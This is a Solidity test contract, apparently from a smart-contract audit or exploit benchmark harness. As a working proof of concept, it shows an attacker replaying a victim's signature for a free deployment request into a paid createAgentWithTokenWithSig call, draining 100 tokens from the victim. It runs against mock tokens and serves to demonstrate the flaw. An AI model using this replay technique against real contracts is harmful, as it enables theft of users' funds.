// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBAD);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        // Normal protocol setup: payment token + create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol for fees (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(feeWallet);

        bytes32 pid = keccak256("project-replay");
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        // Victim signs a deployment-request digest, intending the free
        // createProjectIDAndDeploymentRequestWithSig flow.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker replays the same signature into createAgentWithTokenWithSig,
        // which uses the identical digest and charges the victim's tokens.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), serverURL, address(mockToken), sig);

        assertEq(mockToken.balanceOf(victim), 900e18, "victim should have lost 100e18");
    }
}
